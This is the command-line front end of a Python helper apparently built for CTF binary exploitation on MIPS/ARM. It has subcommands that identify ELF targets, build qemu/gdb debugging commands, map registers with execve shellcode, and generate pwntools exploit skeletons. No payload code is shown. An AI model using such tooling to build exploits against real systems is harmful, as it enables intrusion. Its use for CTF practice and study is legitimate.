def cmd_identify(ns):
    r = identify(ns.elf)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_identify(r))
    return 0


def cmd_qemu(ns):
    r = qemu_cmd(ns.elf, ns.port, ns.lib, ns.strace, ns.gdb_script, ns.out, ns.bp, ns.argv, ns.strace)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_qemu(r))
    return 0


def cmd_regmap(ns):
    r = regmap(ns.arch)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_regmap(r))
    return 0


def cmd_gen_exp(ns):
    r = gen_exp(ns.arch, ns.offset, ns.lib, ns.bin, ns.port, ns.out)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_gen_exp(r))
    return 0


def cmd_selftest(ns):
    r = run_selftest()
    if ns.json:
        emit_json(r)
        return 0 if r["failed"] == 0 else 1
    for it in r["items"]:
        print("%-4s %-24s %s" % ("ok" if it["ok"] else "FAIL", it["check"], it["detail"]))
    print("checks=%d failed=%d" % (r["checks"], r["failed"]))
    return 0 if r["failed"] == 0 else 1


def main(argv=None):
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-cross-arch-mips-arm：跨架构 ELF 识别 + qemu-user 联调 + 寄存器映射 + exp 骨架",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py identify --elf ./busybox-mipsel --json\n"
               "  helper.py qemu-cmd --elf ./bin --port 1234 --lib /usr/mips-linux-gnu --gdb-script --out artifacts/x.gdb\n"
               "  helper.py regmap --arch aarch64\n"
               "  helper.py gen-exp --arch arm --offset 0x24 --out artifacts/exp_arm.py")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("identify", help="ELF 架构/端序/e_flags/ABI → qemu 名 + gdb arch + 库根")
    p.add_argument("--elf", required=True, help="目标 ELF")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_identify)

    p = sub.add_parser("qemu-cmd", help="生成 qemu-user + gdb-multiarch 联调命令（可导 .gdb）")
    p.add_argument("--elf", required=True)
    p.add_argument("--port", type=int, default=None, help="gdbserver 端口，默认 1234")
    p.add_argument("--lib", default=None, help="覆盖 -L 库根")
    p.add_argument("--strace", action="store_true", help="同时给 -strace 变体")
    p.add_argument("--gdb-script", action="store_true", help="生成 .gdb 脚本正文")
    p.add_argument("--bp", action="append", default=None, help="断点绝对地址，可重复：--bp 0x400800")
    p.add_argument("--argv", action="append", default=None, help="透传给目标的参数，可重复")
    p.add_argument("--out", default=None, help=".gdb 脚本落盘路径")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_qemu)

    p = sub.add_parser("regmap", help="传参/返回寄存器映射 + execve shellcode")
    p.add_argument("--arch", required=True,
                   help="x86_64|i386|aarch64|arm|mips|riscv64（别名 arm64/mipsel/rv64 也认）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_regmap)

    p = sub.add_parser("gen-exp", help="按架构生成 pwntools exp 骨架")
    p.add_argument("--arch", required=True)
    p.add_argument("--offset", type=lambda s: int(s, 0), required=True,
                   help="覆盖到返回地址的实测偏移")
    p.add_argument("--lib", default=None, help="qemu -L 库根")
    p.add_argument("--bin", default="./bin")
    p.add_argument("--port", type=int, default=None)
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_gen_exp)

    p = sub.add_parser("selftest", help="内存断言自测")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)

    ns = ap.parse_args(argv)
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
